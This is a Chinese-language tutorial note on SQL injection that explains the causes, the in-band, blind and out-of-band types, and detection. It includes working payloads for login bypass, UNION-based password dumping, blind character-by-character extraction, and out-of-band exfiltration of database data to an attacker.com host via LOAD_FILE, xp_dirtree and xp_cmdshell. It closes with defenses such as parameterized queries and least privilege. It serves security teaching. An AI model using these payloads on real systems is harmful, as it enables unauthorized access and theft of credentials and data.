### 了解SQL注入

#### 1.漏洞成因
Web 应用直接把用户输入**拼接**进 SQL 语句，导致输入被当作**代码**执行，而非**数据**。
**经典拼接代码：**
```php
$query = "SELECT * FROM articles WHERE id = " . $_GET['id'] . " AND public = 1;";
```

**注入 `?id=1 OR 1=1--` 后：**
```sql
SELECT * FROM articles WHERE id = 1 OR 1=1-- AND public = 1;
```

>`OR 1=1` 使条件永真，`--` 注释掉后面的 `AND public = 1`，导致越权读取所有（含私有）数据。

#### 2.三大注入类型分类（按反馈方式）

| 大类                   | 子类                   | 核心特征与利用方式                                    |
| -------------------- | -------------------- | -------------------------------------------- |
| **带内 (In-band)**     | 基于错误 (Error-based)   | 数据库报错直接暴露结构信息。                               |
|                      | 基于联合 (Union-based)   | 用 `UNION SELECT` 拼接查询，结果直接回显在页面上。            |
| **盲注 (Blind)**       | 认证绕过 (Auth Bypass)   | 观察登录是否成功来推断注入结果。                             |
|                      | 基于布尔 (Boolean-based) | 页面内容/状态随条件真假发生微妙变化。                          |
|                      | 基于时间 (Time-based)    | 用 `SLEEP()` 制造延迟，通过响应快慢判断真假。                 |
| **带外 (Out-of-band)** | —                    | 诱导数据库发起外部网络请求（如 DNS），通过其他通道外带数据。带内/盲注不可行时使用。 |

#### 3. 检测方法论（黑盒测试）

**测试所有与数据库交互的输入点：** URL 参数、表单字段（登录/搜索/评论）、Cookie、HTTP 头。

**基础探测字符（按顺序尝试）：**

|测试 Payload|预期现象与含义|
|---|---|
|`'` (单引号)|返回数据库错误 → 大概率存在注入。|
|`"` (双引号)|同上，应对双引号包裹的查询。|
|`;--`|页面行为改变 → 注释语法生效。|
|`OR 1=1`|结果集变化 → 输入直接参与了查询逻辑。|

> **注意**：如果应用屏蔽了错误信息，不要死磕报错。转而观察**行为差异（布尔盲注）**或**响应延迟（时间盲注）**来确认。

### SQL注入常用参数

#### 1.SQL注释（comment）
**语法**：`-- `（双连字符加一个空格）、`#`（井号）、`/* */`（多行注释）
**作用**：注释会让数据库忽略该行后续的所有内容。在注入时，通常用来“剪掉”原始查询后面剩余的 SQL 语法，防止报错。
**实战场景**：绕过登录密码验证。
*   **有效载荷**：在用户名框输入 `admin'-- `
*   **原始查询**：`SELECT * FROM users WHERE username='INPUT' AND password='secret';`
*   **底层执行代码**：

```sql
SELECT * FROM users WHERE username='admin'-- AND password='secret';
```
- **结果**：`--` 之后的所有内容（包括密码检查）都被忽略，攻击者无需密码直接登录。

#### 2. 联合查询 (UNION)

**语法**：`UNION SELECT`  
**作用**：将两个或多个 SELECT 语句的结果合并为一个结果集。  
**核心前提**：前后两个 SELECT 语句**必须返回相同数量的列**，且数据类型兼容。  
**实战场景**：从其他表（如 admins）中提取数据并回显到当前页面。

- **有效载荷**：假设原查询选取 2 列，输入 `1 UNION SELECT username, id FROM admins`
- **底层执行代码**：

```sql
SELECT name, age FROM students WHERE id = 1 
UNION 
SELECT username, id FROM admins;
```

- **结果**：学生的信息和管理员的账号信息被拼接在同一个结果集中返回。

#### 3. LIKE 和通配符

**语法**：`LIKE`，通配符 `%`（匹配任意字符序列）、`_`（匹配单个字符）  
**作用**：执行字符串模式匹配。  
**实战场景**：盲注（Blind SQLi）中，逐个字符枚举数据。

- **有效载荷**：`admin' AND username LIKE 'adm%'--`
- **底层执行代码**：
```sql
SELECT * FROM users WHERE username='admin' AND username LIKE 'adm%'-- ...
```

- **结果**：如果页面返回正常，说明存在以 "adm" 开头的用户（如 admin, administrator）。

#### 4. LIMIT 限制返回行数

**语法**：`LIMIT offset, count`  
**作用**：跳过 `offset` 行，然后返回 `count` 行数据。  
**实战场景**：防止输出被过多结果淹没导致页面崩溃；或者在盲注中，一行一行地提取数据。

- **有效载荷**：`1 UNION SELECT 1, 2 LIMIT 2, 1`
- **底层执行代码**：
```sql
SELECT * FROM users LIMIT 2, 1;
```
- **结果**：跳过前 2 行，只返回第 3 行的数据。

#### 5. 字符串处理函数 (group_concat & concat)

**语法**：`group_concat()`、`concat()`  
**作用**：在通过注入提取数据时，这两个函数非常有用。

**group_concat()**：将多行的值汇总为一个逗号分隔的字符串。是**一次性拖库的神器**。
	payload：
```sql
1 UNION SELECT 1, group_concat(username, ':', password SEPARATOR '<br>') FROM users

# 底层执行: 
SELECT group_concat(username, ':', password SEPARATOR '<br>') FROM users;

# 结果: 一次性回显所有数据，如 `admin:pass123<br>martin:secret<br>jim:work456`
```

**concat()**：将单行内的多个字段值拼接在一起。
	payload：
```sql
	1 UNION SELECT 1, CONCAT(username, ':', password) FROM users
	
	# 底层执行: 生成单行的值，如 `admin:pass123`
```

#### 6. 信息收集基石：information_schema 数据库

**语法**：`information_schema`  
**作用**：每个 MySQL/MariaDB/PostgreSQL 都内置的元数据库。它包含所有其他数据库的元数据（库名、表名、列名）。它是注入时的“藏宝图”。  
**核心表**：
- `information_schema.tables`：存储数据库名 (`table_schema`) 和表名 (`table_name`)。
- `information_schema.columns`：存储表名 (`table_name`) 和列名 (`column_name`)。

**实战场景**：从“我能注入”变成“我知道库里的每一张表和列”。
**有效载荷**（查当前库所有表）：
```payload
1 UNION SELECT 1, group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()
```

**底层执行代码**：

```sql
SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database();
```

**结果**：直接获取当前数据库下的所有表名。

**💡 引擎差异提示**：  
本笔记全程基于 MySQL 语法。其他数据库（MSSQL、PostgreSQL、SQLite、Oracle）有不同的注释语法、系统表和函数。核心概念通用，掌握 MySQL 后迁移很容易。
```text
---
```

### 带内注入（In-band）

**通俗理解**：你通过网页请求把恶意数据注入进去，提取出来的数据也直接显示在你面前的网页响应中。进出都在同一个“带内”通道，最直接、最高效。
#### 1. 基于错误的注入 (Error-based)
**原理**：应用配置不当，直接把数据库的原始报错信息显示在了页面上。攻击者通过故意触发错误，来套取数据库结构甚至数据。
**典型报错信息**：
> `You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''1'' at line 1`
**从报错中能获得的情报**：
- 数据库是 **MySQL**。
- 输入是被**单引号**包裹的。
- 应用没有优雅地处理错误（直接裸奔）。
- 据此，可以设计更精确的载荷，利用报错（如 `extractvalue()`）来爆出数据。
#### 2. 基于联合查询的注入 (Union-based)
这是**拖取大量数据的主力方法**。核心是用 `UNION SELECT` 把自己的查询附加到原查询后面。这不仅仅是拼接，而是一套严密的 6 步方法论：
##### 步骤 1：确定列数
`UNION` 要求前后两个查询的列数必须完全相同。方法：不断递增 `UNION SELECT` 后面的数字，直到报错消失。

```sql
1 UNION SELECT 1          -- 报错（列数不匹配）
1 UNION SELECT 1,2        -- 报错（还是不对）
1 UNION SELECT 1,2,3      -- 成功！说明原表有 3 列
```
##### 步骤 2：确定回显位置

并非所有列的内容都会显示在页面上。方法：把原始查询的 ID 改为一个查不到的值（如 `0` 或 `-1`），这样页面上就只会显示你 `UNION` 后面的值。

```sql
0 UNION SELECT 1,2,3
```
> 这一步拿到数据库名，是后续“拼图”的第一块。

##### 步骤 4：枚举表名

利用内置的 `information_schema.tables` 列出目标库的所有表。

```sql
0 UNION SELECT 1,2,group_concat(table_name) FROM information_schema.tables WHERE table_schema = 'database_name'
```

##### 步骤 5：枚举列名

锁定感兴趣的表（如 `users`），查询它的列名。

```sql
0 UNION SELECT 1,2,group_concat(column_name) FROM information_schema.columns WHERE table_name = 'target_table'
```

##### 步骤 6：提取数据

表和列都已知，直接拖库。

```sql
0 UNION SELECT 1,2,group_concat(username,':',password SEPARATOR '<br>') FROM target_table
```

>这样，用户名和密码就会以可读格式整齐地回显在页面上。

### SQL盲注之身份验证绕过

**通俗理解**：什么是“盲”？就是数据库不给你回显结果，也不报错。你看不到任何数据，只能通过**“应用的行为反应”**（比如有没有登录成功、页面跳没跳转）来推断注入是否生效。身份验证绕过就是盲注里最直观的一个例子。
#### 1. 认证查询的底层逻辑

一般的登录功能，是把用户名和密码发送给服务器，服务器执行类似这样的查询：
```sql
SELECT * FROM users WHERE username='bob' AND password='secret123' LIMIT 1;
```

**后端的判断标准**：只要这个查询返回了**至少一行（行数 > 0）**，系统就认为密码正确，让你登录；返回 0 行就提示密码错误。它绝不会把数据库里的真实内容展示给你。

#### 2. 攻击核心思路

你不需要知道任何真实的账号密码，**只需要让这个查询无论如何都能返回至少一行**即可。

**经典 Payload**：在密码框输入 `' OR 1=1;--`  
**原始查询**：

```sql
SELECT * FROM users WHERE username='INPUT' AND password='INPUT' LIMIT 1;
```

**底层执行代码**：

```sql
SELECT * FROM users WHERE username='' OR 1=1;--' AND password='anything' LIMIT 1;
```

**拆解分析**：

- `username=''`：查不到空的用户名。
- `OR 1=1`：**永真条件**。因为 `OR` 的优先级，只要后面成立，整个 `WHERE` 子句就成立。
- `;--`：分号结束语句，`--` 把后面的密码校验全部注释掉。
- **结果**：数据库返回了 users 表里的所有行，应用程序以为验证通过，直接让你以**第一个用户（通常是管理员 admin）**的身份登录。

#### 3. 针对特定用户登录

如果你已经知道管理员的用户名是 `admin`，就不需要用 `OR 1=1` 去碰运气了，直接精确打击：  
**Payload**：在用户名输入 `admin'--`  
**底层执行代码**：

```sql
SELECT * FROM users WHERE username='admin'--' AND password='anything' LIMIT 1;
```
**结果**：密码检查被彻底注释掉，直接以 admin 登录。

#### 4. 万能变体与绕过技巧

Payload 取决于后端的查询结构，如果常规的失效，试试这些：

- `' OR 1=1;--` —— 经典款，适用于单引号包裹。
- `' OR 1=1#` —— 用 `#` 替代 `--` 注释（MySQL 特有）。
- `" OR 1=1--` —— 针对双引号包裹的查询。
- **盲测技巧**：有些应用只把用户名拼进查询，有些只拼密码。**两个输入框都要试**。
#### 5. 现场检测 (黑盒测试)

在渗透测试中，这是最先尝试的手法：

1. 用户名随便填，密码随便填，观察是否报错或提示无效。
2. 用户名输入 `' OR 1=1;--`，密码随便填个字符串。
3. **如果成功登录，说明存在 SQL 注入。**

### SQL盲注之布尔和基于时间

**核心认知**：当网页连“报错”和“内容变化”都不给你时，你只能像盲人摸象一样，通过一问一答（是非题），把数据一个字符一个字符地“磨”出来。这就是盲注的本质：**把 SQL 注入变成了“猜谜游戏”**。
#### 1. 基于布尔的盲注 (Boolean-based)
**原理**：应用会返回两种状态（真/假），比如页面内容不同、JSON 返回 `{"taken": true}` 或 `{"taken": false}`。你利用这种“二态反馈”向数据库提问。
**实战推演**：
假设有一个检查用户名是否被占用的功能：`?username=admin` 返回 `{"taken": true}`。
后端查询：`SELECT * FROM users WHERE username = 'INPUT' LIMIT 1;`
*   **步骤 1：确认注入**。输入 `admin123' UNION SELECT 1,2,3 WHERE database() LIKE '%';-- `
    👉 *解释*：`%` 匹配任何值，条件永远为真。如果页面返回 `{"taken": true}`，说明注入生效。
*   **步骤 2：逐字符猜解库名**。把通配符换成特定字母：
    `admin123' UNION SELECT 1,2,3 WHERE database() LIKE 'a%';-- `
    👉 *解释*：如果返回 `false`，说明库名不是以 `a` 开头；换成 `b%`，直到返回 `true`，说明第一个字母找到了。然后猜第二个字母 `a%` 变成 `ab%`，以此类推。
*   **步骤 3：查表和列**。
    `admin123' UNION SELECT 1,2,3 FROM information_schema.tables WHERE table_schema = 'db_name' AND table_name LIKE 'a%';-- `
    👉 *解释*：同样的方法，把 `information_schema` 里的表名、列名、最终数据一个个猜出来。
> **痛点**：这太慢了！每个字符都要发多个请求。但它极其可靠，即使所有其他的输出通道都被锁死，它依然能工作。
#### 2. 基于时间的盲注 (Time-based)
**原理**：应用在视觉上完全没有任何可供操作的线索（内容、状态码、响应头全部一样）。你唯一的信号就是**响应时间**。
利用 MySQL 的 `SLEEP()` 函数强行让数据库暂停。**条件为真时卡顿，为假时秒回。**
*   **Payload 示例**：
    `admin123' UNION SELECT SLEEP(5),2 WHERE database() LIKE 's%';-- `
    👉 *解释*：如果库名以 `s` 开头，数据库卡 5 秒，响应延迟；如果不是，瞬间返回。
*   **步骤 1：找列数**。和时间盲注结合，试探列数：
```sql
admin123' UNION SELECT SLEEP(5);--        -- 没延迟（列数不对）
admin123' UNION SELECT SLEEP(5),2;--      -- 延迟 5 秒（说明有 2 列）
```
- **步骤 2：枚举数据**。和布尔盲注一样的套路，只是你不再看页面内容，而是**死盯着秒表看**。延迟了=真，没延迟=假。

> **注意**：网络延迟会影响时间盲注。在连接不稳定的情况下，自然延迟可能被误认为“注入成功”。实战中通常把睡眠时间设为 5-10 秒，并且每个字符要测试两三次以确保准确。

#### 3. 何时用哪种？（决策树）

| 场景（剧情）                   | 采用技术           |
| ------------------------ | -------------- |
| 应用在真与假时显示的内容不同（哪怕很细微）    | 基于布尔的盲注        |
| 应用响应无论如何看起来都一样           | 基于时间的盲注        |
| 基于时间的设置被 WAF 拦截，或网络极度不稳定 | 带外注入 (OOB，下一节) |

#### 4. 跨数据库引擎的差异

在 MSSQL（SQL Server）中，没有 `SLEEP()` 函数，对应的延迟函数是：  
`WAITFOR DELAY '0:0:5'`

### 带外SQL注入

**核心概念**：之前的注入都是“在同一频道”收发消息（你看网页回显）。而带外注入是：**你通过网页发起攻击，但强迫数据库主动向你自己控制的服务器（DNS 或 HTTP）发送请求，并把偷到的数据藏在请求里**。
#### 1. 什么时候用 OOB？（绝境求生）
只有当前面所有的路都被堵死时，才考虑 OOB：
- **带内失效**：应用不显示查询结果，也不报错。
- **布尔盲注失效**：无论条件真假，响应看起来完全一样。
- **时间盲注失效**：网络极度不稳定，或者 `SLEEP()` 被 WAF 彻底拦截。
- **前提条件**：数据库服务器必须能向外发起网络连接（很多严格的生产环境防火墙会禁止数据库外连，那就真废了）。
#### 2. OOB 的双通道原理
- **攻击通道**：你用普通的 HTTP 请求把恶意 Payload 打给网页。
- **数据通道**：数据库服务器向你的服务器发起外部网络请求（DNS 或 HTTP），**数据就藏在请求的子域名或 URL 里**。
#### 3. MySQL 的 DNS 外带（核心）
MySQL 最常见的 OOB 方法是利用 `LOAD_FILE()` 函数触发 DNS 查询。把要偷的数据当做子域名拼接进去。
**Payload 示例**：

```sql
SELECT LOAD_FILE(CONCAT('\\\\', (SELECT database()), '.attacker.com\\share'));
```

**底层执行逻辑**：

1. `(SELECT database())` 获取库名，假设是 `webapp_db`。
2. `CONCAT()` 拼接出 `\\webapp_db.attacker.com\share`。
3. `LOAD_FILE()` 尝试读取这个 UNC 路径，**触发对 `webapp_db.attacker.com` 的 DNS 查询**。
4. 你在自己的 DNS 服务器日志里，看到有人请求了 `webapp_db.attacker.com`，数据成功外带。  
    _注：这个技巧在 Windows 系统的 MySQL 上效果最好。_

#### 4. MSSQL 的专属技术

SQL Server 有更直接的存储过程：

- **`xp_dirtree`**：通过列出远程目录来触发 DNS。
```sql
EXEC master..xp_dirtree '\\attacker.com\share';
```

- **`xp_cmdshell`**（如果开启）：直接执行系统命令外带数据。
```sql
EXEC xp_cmdshell 'nslookup data.attacker.com';
```

#### 5. 如何接收外带数据？

你需要一个能接收并记录 DNS/HTTP 请求的平台：

- **Burp Collaborator**：Burp 专业版自带，给你一个随机域名，记录所有请求。
- **Interactsh**：免费开源的自托管工具。
- **自定义服务器**：用 Python 起一个简易的 HTTP/DNS 服务器。

#### 6. OOB 的局限性

- 数据库必须有**出网权限**。
- 极度依赖**数据库类型**（不同数据库语法完全不一样）。
- **DNS 长度限制**：子域名标签最大 63 个字符，长数据需要分段外带。
- 速度比直接拖库慢且不稳定。

### 修复与预防

作为红队/渗透测试人员，发现漏洞只是第一步，**在报告中给出正确的修复建议**才是专业性的体现。防御措施按有效性排序如下：
#### 1. 预备语句 / 参数化查询 (Prepared Statements) —— 终极解法
**核心原理**：将 SQL 的“代码”与用户输入的“数据”彻底分离。开发人员先写好带占位符的查询结构，数据库再单独接收用户输入，**永远只把输入当成纯文本数据，绝不把它当成可执行的 SQL 代码**。
*   **反面教材（PHP 直接拼接）**：

```php
$query = "SELECT * FROM users WHERE username='" . $_POST['username'] . "'";
$result = mysqli_query($conn, $query);
```

👉 _后果_：输入 `' OR 1=1--` 直接打破引号，注入生效。

**正确写法（PDO预处理）**：

```php
$stmt = $pdo->prepare("SELECT * FROM users WHERE username = ?");
$stmt->execute([$_POST['username']]);
```

- 👉 _效果_：`?` 是占位符，输入的内容永远被当作字面字符串处理，注入彻底消失。

**Python 正确写法**：

```python
cursor.execute("SELECT * FROM users WHERE username = %s", (username,))
```

- 👉 _注意_：`%s` 是占位符，必须把用户输入作为元组传给 `execute()`，**绝不能手写 f-string 拼接**。
> **结论**：每种语言和框架都支持这种模式，这是能真正消灭 SQL 注入的唯一方法。

#### 2. 输入验证 (Input Validation) —— 辅助防御

在数据到达数据库之前，控制应用接受什么内容。

- **最佳实践：白名单验证（Allow-list）**。明确定义什么是合法的，其他全拒绝。比如 ID 参数必须是纯数字：
```php
if (!ctype_digit($_GET['id'])) { die("Invalid input"); }
```

**避坑**：不要只依赖黑名单（过滤 `'`、`--` 等字符），极易被双重编码、替代语法绕过。应配合参数化查询使用


#### 3. 特殊字符转义 (Escaping) —— 最后的底线

在特殊字符（如单引号 `'` 变成 `\'`）前加反斜杠，让数据库把它当字面值。但这很脆弱，不同数据库引擎规则不同。**仅在无法重构的遗留代码中作为最后手段使用**。

#### 4. 最小特权原则 (Principle of Least Privilege) —— 纵深防御

即使代码写得烂被注入了，也要限制“爆炸半径”。

- 数据库账号**只能给必须的权限**。如果应用只是读，就只给 `SELECT`。
- **绝对不要**用 `root` 或 `sa` 账号连接数据库。
- 敏感表（如用户密码表）应该只允许特定的存储过程访问。

#### 5. Web 应用防火墙 (WAF) —— 聊胜于无

拦截 `' OR 1=1`、`UNION SELECT` 等已知特征。

- **局限性**：WAF 可以被编码、混淆、替代语法绕过。它是补充防线，**不能替代安全的代码**。